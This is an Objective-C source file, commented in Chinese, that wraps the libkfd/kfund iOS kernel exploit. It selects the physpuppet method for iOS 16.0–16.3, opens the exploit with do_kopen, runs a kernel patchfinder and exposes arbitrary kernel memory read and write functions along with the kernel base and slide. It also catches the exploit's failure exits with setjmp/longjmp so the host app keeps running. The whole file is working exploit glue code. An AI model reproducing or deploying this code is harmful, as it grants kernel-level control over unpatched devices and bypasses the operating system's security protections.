// obs_kernel.m —— 内核读写封装（调用 kfund 的 krw 层，不直接包含 libkfd.h）
//
// 注意：libkfd 是「纯头文件实现」，只能被一个编译单元包含，否则会重复定义。
// krw.m 已经包含了它，本文件只使用 krw.h 暴露的接口。

#import <Foundation/Foundation.h>
#include <setjmp.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

#include "fun/krw.h"
#include "kpf/patchfinder.h"

// libkfd 失败路径里的 exit(1) 被 -Dexit=obs_kfd_exit_hook 重定向到下面这个函数
static jmp_buf g_jb;
static volatile int g_jb_active = 0;

void obs_kfd_exit_hook(int code)
{
    (void)code;
    if (g_jb_active) {
        longjmp(g_jb, 1);
    }
    // 没有可回退的上下文时静默返回，避免直接杀掉 App
}

static uint64_t g_kfd = 0;
static char g_status[256] = "未初始化";

// enum puaf_method / kread_method / kwrite_method 的数值（来自 libkfd.h）
enum {
    OBS_PUAF_PHYSPUPPET = 0,
    OBS_PUAF_SMITH      = 1,
    OBS_PUAF_LANDA      = 2
};
enum {
    OBS_KREAD_KQUEUE = 0,
    OBS_KREAD_SEM    = 1
};
enum {
    OBS_KWRITE_DUP   = 0,
    OBS_KWRITE_SEM   = 1
};

const char *obs_kernel_init(void)
{
    if (g_kfd) {
        snprintf(g_status, sizeof(g_status), "已就绪 kfd=0x%llx", (unsigned long long)g_kfd);
        return g_status;
    }

    // iOS 16.0 - 16.3 用 physpuppet
    uint64_t puaf = OBS_PUAF_PHYSPUPPET;
    uint64_t kread_m = OBS_KREAD_KQUEUE;
    uint64_t kwrite_m = OBS_KWRITE_DUP;

    if (setjmp(g_jb) == 0) {
        g_jb_active = 1;
        g_kfd = do_kopen(2048, puaf, kread_m, kwrite_m);
        g_jb_active = 0;
    } else {
        g_jb_active = 0;
        g_kfd = 0;
        snprintf(g_status, sizeof(g_status), "kopen 失败（漏洞不适用或已修补）");
        return g_status;
    }

    if (!g_kfd) {
        snprintf(g_status, sizeof(g_status), "kopen 返回 0");
        return g_status;
    }

    uint64_t kbase = get_vm_kernel_link_addr();

    if (setjmp(g_jb) == 0) {
        g_jb_active = 1;
        run_kfd_patchfinder(g_kfd, kbase);
        g_jb_active = 0;
    } else {
        g_jb_active = 0;
        snprintf(g_status, sizeof(g_status), "kopen OK(0x%llx) 但 patchfinder 失败",
                 (unsigned long long)g_kfd);
        return g_status;
    }

    snprintf(g_status, sizeof(g_status), "内核读写就绪 · kfd=0x%llx · kbase=0x%llx · slide=0x%llx",
             (unsigned long long)g_kfd,
             (unsigned long long)kbase,
             (unsigned long long)get_kslide());
    return g_status;
}

int obs_kernel_read(uint64_t kaddr, void *dst, uint64_t size)
{
    if (!g_kfd || !dst || size == 0) return -1;
    if (setjmp(g_jb) == 0) {
        g_jb_active = 1;
        do_kread(kaddr, dst, size);
        g_jb_active = 0;
        return 0;
    }
    g_jb_active = 0;
    return -2;
}

int obs_kernel_write(uint64_t kaddr, const void *src, uint64_t size)
{
    if (!g_kfd || !src || size == 0) return -1;
    if (setjmp(g_jb) == 0) {
        g_jb_active = 1;
        do_kwrite((void *)src, kaddr, size);
        g_jb_active = 0;
        return 0;
    }
    g_jb_active = 0;
    return -2;
}

int obs_kernel_ready(void) { return g_kfd ? 1 : 0; }
uint64_t obs_kernel_base(void) { return get_vm_kernel_link_addr(); }
uint64_t obs_kernel_slide(void) { return g_kfd ? get_kslide() : 0; }
